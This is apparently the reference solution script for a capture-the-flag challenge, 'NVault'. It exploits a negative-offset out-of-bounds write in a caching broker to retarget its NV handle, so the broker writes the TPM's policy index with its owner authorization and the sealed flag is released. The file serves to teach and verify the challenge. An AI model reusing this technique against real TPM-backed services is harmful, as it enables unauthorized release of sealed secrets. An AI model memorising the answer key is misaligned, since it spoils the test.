#!/usr/bin/env python3
"""NVault reference solution.

Talks to the same menu service a player talks to, and asserts every step, so a
partial or accidental success cannot be reported as a win.

The flag only comes out because the broker is made to write the TPM's
POLICY_NV index with the owner authorization it holds; the TPM then evaluates
PolicyNV against that real NV state and releases the sealed object.
"""

from __future__ import annotations

import argparse
import os
import sys

HERE = os.path.dirname(os.path.abspath(__file__))


def _find_client() -> str:
    candidates = [
        os.environ.get("NV_PLAYER_DIR", ""),
        os.path.join(os.path.dirname(HERE), "handout"),
        "/opt/nvault",
        HERE,
    ]
    for cand in candidates:
        if cand and os.path.isfile(os.path.join(cand, "nvault.py")):
            return cand
    raise SystemExit("cannot locate nvault.py (set NV_PLAYER_DIR)")


sys.path.insert(0, _find_client())
from nvault import Session, MenuError  # noqa: E402

MAGIC = bytes.fromhex("0102030405060708")
RETARGET = bytes.fromhex("2000500101000000")   # nv_handle = POLICY_NV, dirty = 1
EXPECTED_DIGEST = "64ed03ac54309cc063f706f9b04d36432c1adaacc6a15b05c049c74bcf59d300"


def ok(msg: str) -> None:
    print(f"[+] {msg}")


def step(msg: str) -> None:
    print(f"[*] {msg}")


def fail(msg: str) -> "NoReturn":  # type: ignore[name-defined]
    print(f"[-] {msg}", file=sys.stderr)
    raise SystemExit(1)


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(description="NVault reference solution")
    ap.add_argument("--host", default=os.environ.get("NV_HOST", "127.0.0.1"))
    ap.add_argument("--port", type=int, default=int(os.environ.get("NV_PORT", "1337")))
    ap.add_argument("--ssl", action="store_true",
                    default=os.environ.get("NV_SSL", "").lower() not in ("", "0", "no", "false"),
                    help="connect with TLS (the public instance endpoint)")
    ap.add_argument("--expected", default=os.environ.get("EXPECTED_FLAG", ""),
                    help="assert the recovered flag equals this value")
    args = ap.parse_args(argv)

    def session() -> Session:
        return Session(args.host, args.port, use_ssl=args.ssl)

    # ------------------------------------------------------------------
    step("reading POLICY_NV through the service")
    with session() as s:
        policy = s.read_nv_bytes(2)
    if policy[:8] != b"\x00" * 8:
        fail(f"POLICY_NV is not in its initial state: {policy[:8].hex()}")
    ok(f"POLICY_NV starts as {policy[:8].hex()} (policy unsatisfied)")

    # ------------------------------------------------------------------
    step("confirming the flag is not available before exploitation")
    with session() as s:
        out = s.unseal()
    if "[+] flag" in out:
        fail("the flag came out before the TPM state changed")
    ok("unseal is refused")

    with session() as s:
        out = s.policy_check()
    if "[+] PolicyNV" in out:
        fail("PolicyNV passed while POLICY_NV is zeroed")
    ok("PolicyNV reports the comparison is false")

    # ------------------------------------------------------------------
    step("normal writeback (control case)")
    with session() as s:
        s.write(0, MAGIC)
        s.sync()
    with session() as s:
        public = s.read_nv_bytes(1)
        policy = s.read_nv_bytes(2)
    if public[:8] != MAGIC:
        fail(f"PUBLIC_NV was not updated: {public[:8].hex()}")
    ok(f"PUBLIC_NV[0:8) = {public[:8].hex()} (normal path works)")
    if policy[:8] != b"\x00" * 8:
        fail("a normal sync modified POLICY_NV")
    ok("POLICY_NV is untouched by the normal path")

    with session() as s:
        if "[+] flag" in s.unseal():
            fail("cached data alone was enough to unseal")
    ok("cache contents alone do not satisfy the policy")

    # ------------------------------------------------------------------
    step("overwriting nv_handle || dirty through the negative-offset write")
    with session() as s:
        s.write(0, MAGIC)
        s.write(-8, RETARGET)
        status = s.status()
        if "handle 0x01500020" not in status:
            fail("the out-of-bounds write did not retarget the cache handle")
        if "dirty 1" not in status:
            fail("the out-of-bounds write did not set the dirty flag")
        ok("cache now reports handle 0x01500020, dirty 1")

    # A different connection: the TPM's real state must still be zeroed.
    with session() as s:
        if s.read_nv_bytes(2)[:8] != b"\x00" * 8:
            fail("POLICY_NV changed before sync")
    ok("PROVE: the real TPM state is still zeroed - a cached handle is not state")

    # ------------------------------------------------------------------
    step("sync - the broker writes POLICY_NV with its owner authorization")
    with session() as s:
        s.write(0, MAGIC)
        s.write(-8, RETARGET)
        out = s.sync()
    if "[+] committed" not in out:
        fail(f"sync failed: {out.strip()}")

    with session() as s:
        policy = s.read_nv_bytes(2)
    if policy[:8] != MAGIC:
        fail(f"POLICY_NV was not written through the service: {policy[:8].hex()}")
    ok(f"POLICY_NV[0:8) = {policy[:8].hex()}")

    # ------------------------------------------------------------------
    step("policy session over the changed NV state")
    with session() as s:
        out = s.policy_check()
    if "[+] PolicyNV" not in out:
        fail(f"PolicyNV still fails: {out.strip()}")
    if EXPECTED_DIGEST not in out:
        fail(f"session digest is not the sealed object's policy: {out.strip()}")
    ok(f"PolicyNV passes, session digest {EXPECTED_DIGEST[:16]}...")

    # ------------------------------------------------------------------
    step("unseal")
    with session() as s:
        out = s.unseal()
    if "[+] flag:" not in out:
        fail(f"unseal refused: {out.strip()}")

    flag = out.split("[+] flag:", 1)[1].strip()
    ok(f"flag: {flag}")

    if args.expected and flag != args.expected.strip():
        fail(f"recovered flag does not match the deployed flag ({args.expected.strip()!r})")
    if args.expected:
        ok("flag matches the deployed flag exactly")

    return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except MenuError as exc:
        print(f"[-] service error: {exc}", file=sys.stderr)
        sys.exit(1)
